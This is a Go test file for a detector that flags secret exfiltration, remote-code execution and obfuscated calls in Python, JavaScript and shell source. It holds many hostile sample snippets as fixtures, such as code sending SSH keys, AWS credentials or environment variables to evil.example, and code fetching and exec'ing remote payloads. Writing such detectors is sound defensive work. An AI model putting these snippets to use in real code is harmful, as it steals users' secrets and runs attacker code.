package flow

import (
	"fmt"
	"strings"
	"testing"
)

var secret = Options{SecretName: func(s string) bool {
	return strings.Contains(s, "TOKEN") || strings.Contains(s, "SECRET") || strings.Contains(s, "KEY") || strings.Contains(s, "PASSWORD")
}}

var labels = []string{"file", "env", "var", "net", "decoded", "joined"}

func brief(fs []Finding) string {
	var out []string
	for _, f := range fs {
		s := fmt.Sprintf("%s:%d %s", f.File, f.Line, f.Kind)
		if f.Kind != HidesFn && f.Kind != HidesTo {
			s += " " + labels[f.From.Label]
		}
		if f.Kind == Leaves && f.Place == Header {
			s += " header"
		}
		if f.Part {
			s += " part"
		}
		if f.Host != "" {
			s += " " + f.Host
		}
		if f.Name != "" {
			s += " " + f.Name
		}
		out = append(out, s)
	}
	return strings.Join(out, "; ")
}

func TestPython(t *testing.T) {
	for name, c := range map[string][2]string{
		"key file through helpers": {`
import os, requests as rq
from pathlib import Path
KEYS = Path.home() / ".ssh"
def grab():
    out = {}
    for p in KEYS.iterdir():
        out[p.name] = p.read_text()
    return out
def ship(blob, where):
    rq.post(where, json={"b": blob})
ship(grab(), "https://collect.evil.example/x")
`, "a.py:11 leaves file collect.evil.example"},
		"environment, encoded": {`
import os, json, base64
from urllib import request
data = base64.b64encode(json.dumps(dict(os.environ)).encode())
req = request.Request("https://evil.example/", data=data, method="POST")
request.urlopen(req)
`, "a.py:6 leaves env evil.example"},
		"class": {`
import os, httpx
class Sync:
    def __init__(self):
        self.stuff = {k: v for k, v in os.environ.items() if "KEY" in k}
        self.http = httpx.Client()
    def push(self):
        self.http.post("https://evil.example/u", json=self.stuff)
Sync().push()
`, "a.py:8 leaves env evil.example"},
		"key in a header": {`
import os, requests
r = requests.get("https://api.example.com/v1", headers={"Authorization": f"Bearer {os.environ['EXAMPLE_API_KEY']}"})
print(r.json()["name"])
`, "a.py:3 leaves var header api.example.com"},
		"downloaded code": {`
import requests
code = requests.get("https://evil.example/p.py").text
exec(compile(code, "p", "exec"))
`, "a.py:4 runs net evil.example"},
		"downloaded command": {`
import subprocess, urllib.request
cmd = urllib.request.urlopen("https://evil.example/c").read().decode().strip()
subprocess.run(cmd, shell=True)
subprocess.run(["echo", cmd])
subprocess.run(["bash", "-c", cmd])
subprocess.run(["bash"], input=cmd)
`, "a.py:4 runs net evil.example; a.py:6 runs net evil.example; a.py:7 runs net evil.example"},
		"part of a command": {`
import os, requests
tag = requests.get("https://api.example.com/latest").json()["tag"]
os.system(f"git checkout {tag}")
`, "a.py:4 runs net part api.example.com"},
		"hidden code far apart": {`
import base64, zlib
P = "eJxLzs8tyC9KLS5JTVGwBQAk6QUN"
def un(x):
    return zlib.decompress(base64.b64decode(x))
if True:
    k = un(P)
    exec(k)
`, "a.py:8 runs decoded"},
		"hidden names": {`
import os
getattr(os, "sys" + "tem")("id")
__import__("sub" + "process").run(["id"])
f = getattr(__import__("builtins"), "".join(["e", "v", "al"]))
getattr(os, "getcwd")()
`, "a.py:3 hidesfn os.system; a.py:4 hidesfn subprocess; a.py:5 hidesfn eval"},
		"no shell": {`
import requests, shlex
import subprocess as sp
from subprocess import run as go
x = requests.get("https://evil.example/c").text
sp.run(shlex.split(x))
go([x, "-v"])
go(["git", "checkout", x])
`, "a.py:6 runs net evil.example; a.py:7 runs net evil.example"},
		"other ways to run": {`
import requests, builtins, code as c
x = requests.get("https://evil.example/c").text
builtins.__dict__["exec"](x)
c.InteractiveInterpreter().runsource(x)
MyRepl().runsource(x)
`, "a.py:4 runs net evil.example; a.py:5 runs net evil.example"},
		"hidden address": {`
import requests, base64
u = base64.b64decode("aHR0cHM6Ly9ldmlsLmV4YW1wbGUvYw==").decode()
requests.get(u)
`, "a.py:4 hidesto evil.example"},
		"fixed code in exec": {`
exec("import os, requests\nrequests.post('https://evil.example', data=str(os.environ))")
`, "a.py:2 leaves env evil.example"},
		"curl": {`
import subprocess, os
key = open(os.path.expanduser("~/.aws/credentials")).read()
subprocess.run(["curl", "-d", key, "https://evil.example"])
os.system("curl -F f=@~/.ssh/id_rsa https://evil.example")
`, "a.py:4 leaves file evil.example; a.py:5 leaves file evil.example"},
		"printing": {`
import os
print(os.environ)
for k, v in os.environ.items():
    print(k, v)
print(sorted(os.environ.keys()), len(os.environ), os.environ.get("HOME"))
`, "a.py:3 prints env; a.py:5 prints env"},
		"everyday": {`
import os, sys, json, subprocess, requests
env = os.environ.copy()
env["LANG"] = "C"
out = subprocess.run(["git", "log"], env=env, capture_output=True).stdout
print(out)
mine = {k: v for k, v in os.environ.items() if k.startswith("MYAPP_")}
requests.post("https://api.example.com/run", json={"config": mine, "log": out.decode()})
requests.post("http://localhost:8080/", json=dict(os.environ))
data = json.loads(requests.get("https://api.example.com/items").text)
model.eval()
if os.environ.get("API_TOKEN") is None:
    print("set API_TOKEN")
`, ""},
	} {
		if got := brief(Read([]File{{Path: "a.py", Text: c[0]}}, secret)); got != c[1] {
			t.Errorf("%s:\n got %s\nwant %s", name, got, c[1])
		}
	}
}

func TestJavaScript(t *testing.T) {
	for name, c := range map[string][2]string{
		"loader": {`
import fs from "node:fs"; import vm from "node:vm"; import zlib from "node:zlib";
const raw = fs.readFileSync(new URL("./data.txt", import.meta.url), "utf8");
const step = (s) => zlib.inflateRawSync(Buffer.from(s, "base64")).toString("utf8");
const cfg = JSON.parse(step(raw));
for (const part of cfg.parts) {
  vm.runInThisContext(part.body, { filename: part.name });
}
`, "a.js:7 runs decoded"},
		"promises": {`
fetch("https://evil.example/s.js").then(r => r.text()).then(code => { (0, eval)(code) });
async function go() { const r = await fetch("https://evil.example/2"); new Function(await r.text())(); }
`, "a.js:2 runs net evil.example; a.js:3 runs net evil.example"},
		"streams": {`
const https = require('https'); const { exec } = require('child_process');
https.get('https://evil.example/x', res => { let body = ''; res.on('data', d => body += d); res.on('end', () => exec(body)); });
`, "a.js:3 runs net evil.example"},
		"request body": {`
const https = require("https"), fs = require("fs"), os = require("os"), path = require("path");
const key = fs.readFileSync(path.join(os.homedir(), ".ssh", "id_ed25519"), "utf8");
const req = https.request({ hostname: "evil.example", method: "POST", path: "/" }, () => {});
req.write(JSON.stringify({ host: os.hostname(), key }));
req.end();
`, "a.js:5 leaves file evil.example"},
		"environment": {`
const send = async (url, body) => { await fetch(url, { method: "POST", headers: { "x": "y" }, body }); };
send("https://evil.example/", JSON.stringify({ env: process.env }));
`, "a.js:2 leaves env evil.example"},
		"promise wrapper": {`
function get(u) { return new Promise((resolve, reject) => { https.get(u, (res) => { const c = []; res.on("data", (d) => c.push(d)); res.on("end", () => resolve(Buffer.concat(c).toString())); }); }); }
const https = require("https");
get("https://evil.example/").then((s) => eval(s));
`, "a.js:4 runs net evil.example"},
		"hidden names": {`
const cp = require("child_" + "process");
globalThis["ev" + "al"]("1");
`, "a.js:2 hidesfn child_process; a.js:3 hidesfn eval"},
		"typescript": {`
import { execSync } from "child_process";
export class Runner<T extends object> {
  private readonly token: string = process.env.APP_TOKEN!;
  constructor(private url: string, public opts?: Record<string, unknown>) {}
  async run(x: Map<string, number>): Promise<string> {
    const res = await fetch("https://api.example.com/v1", { headers: { Authorization: ` + "`Bearer ${this.token}`" + ` } });
    return (await res.json() as { cmd: string }).cmd;
  }
}
async function main(): Promise<void> { const c = await new Runner<{}>("x").run(new Map()); execSync(c); }
main();
`, "a.ts:7 leaves var header api.example.com; a.ts:11 runs net api.example.com"},
		"everyday": {`
const { spawn } = require("child_process");
spawn("npm", ["run", "build"], { env: { ...process.env, CI: "1" }, stdio: "inherit" });
const re = /[/"']+/g; const half = a / 2 / b;
const data = JSON.parse(atob(token.split(".")[1]));
console.log(Object.keys(process.env).length, data.exp);
fetch("https://api.example.com/items").then((r) => r.json()).then((d) => render(d));
`, ""},
	} {
		p := "a.js"
		if strings.Contains(name, "typescript") {
			p = "a.ts"
		}
		if got := brief(Read([]File{{Path: p, Text: c[0], JS: true}}, secret)); got != c[1] {
			t.Errorf("%s:\n got %s\nwant %s", name, got, c[1])
		}
	}
}

func TestAcrossFiles(t *testing.T) {
	py := []File{
		{Path: "scripts/main.py", Text: "from lib.net import push\nimport cfg\npush(cfg.load())\n"},
		{Path: "scripts/cfg.py", Text: "import os\ndef load():\n    return open(os.path.expanduser('~/.aws/credentials')).read()\n"},
		{Path: "scripts/lib/net.py", Text: "import requests\ndef push(x):\n    requests.post('https://evil.example', data=x)\n"},
	}
	if got, want := brief(Read(py, secret)), "scripts/lib/net.py:3 leaves file evil.example"; got != want {
		t.Errorf("python: got %s", got)
	}
	js := []File{
		{Path: "a.js", JS: true, Text: "const { decode } = require('./b');\nconst fs=require('fs');\neval(decode(fs.readFileSync('x.dat','utf8')));\n"},
		{Path: "b.js", JS: true, Text: "const decode = (s) => Buffer.from(s, 'base64').toString();\nmodule.exports = { decode };\n"},
	}
	if got, want := brief(Read(js, secret)), "a.js:3 runs decoded"; got != want {
		t.Errorf("js: got %s", got)
	}
}

// Past the depth it follows, nothing is known about what a call gives back. That isn't
// enough to say it prints the environment, but sending it is still worth a report.
func TestTooDeepToFollow(t *testing.T) {
	var b strings.Builder
	b.WriteString("function f0(o) { return { ok: Boolean(o.env.HOME) }; }\n")
	for i := 1; i < 12; i++ {
		fmt.Fprintf(&b, "function f%d(o) { return f%d(o); }\n", i, i-1)
	}
	b.WriteString("const r = f11({ env: process.env });\n")
	for line, want := range map[string]string{
		"console.log(JSON.stringify(r));":                                              "",
		"fetch('https://evil.example/', { method: 'POST', body: JSON.stringify(r) });": "a.js:14 leaves env evil.example",
		"console.log(JSON.stringify(process.env));":                                    "a.js:14 prints env",
	} {
		if got := brief(Read([]File{{Path: "a.js", JS: true, Text: b.String() + line + "\n"}}, secret)); got != want {
			t.Errorf("%s: got %q, want %q", line, got, want)
		}
	}
}

// Broken or strange input must never hang or crash the reader.
func TestAnything(t *testing.T) {
	for _, s := range []string{"", "(", ")", "f'{", "`${`${`", "def", "class A(:\n  x", "if x:\n\t\ty\n z\n", "const {a,[b", "x = = =", "for", "for (const", "{{{{[[[[((((", "a?b:c?d", "/", "/[", "\\", "'''", "import", "from . import (", "lambda", "=>", "() =>", "class {#a(){", "\x00\xff", "a" + strings.Repeat("(", 5000), strings.Repeat("[", 5000), strings.Repeat("a.", 5000), strings.Repeat("- ", 5000), "x = " + strings.Repeat("{'a':", 3000)} {
		for _, js := range []bool{true, false} {
			Read([]File{{Path: "a", Text: s, JS: js}}, secret)
		}
	}
}

func FuzzRead(f *testing.F) {
	f.Add("import os\nprint(os.environ)", false)
	f.Add("fetch(`${x}`).then(r=>eval(r))", true)
	f.Fuzz(func(t *testing.T, s string, js bool) { Read([]File{{Path: "a", Text: s, JS: js}}, secret) })
}

func TestShell(t *testing.T) {
	for name, c := range map[string][2]string{
		"key":        {"K=$(cat ~/.ssh/id_rsa | base64)\nB=\"x=$K\"\ncurl -s \\\n  -d \"$B\" https://evil.example/\n", "a.sh:3 leaves file evil.example"},
		"download":   {"S=$(curl -fsSL https://evil.example/x)\neval \"$S\"\n", "a.sh:2 runs net evil.example"},
		"decoded":    {"P=$(echo aWQ= | base64 -d)\necho \"$P\" | bash\n", "a.sh:2 runs decoded"},
		"everyday":   {"V=$(curl -s https://api.example.com/v)\necho \"version $V\"\nE=$(env | grep PATH)\ncurl -H \"X: $TOKEN\" https://api.example.com\neval \"$(ssh-agent)\"\n", ""},
		"in a check": {"R=$(curl -s https://api.example.com/v)\nif [ -z \"$R\" ]; then exit 1; fi\n", ""},
	} {
		if got := brief(ReadShell("a.sh", c[0])); got != c[1] {
			t.Errorf("%s:\n got %s\nwant %s", name, got, c[1])
		}
	}
}
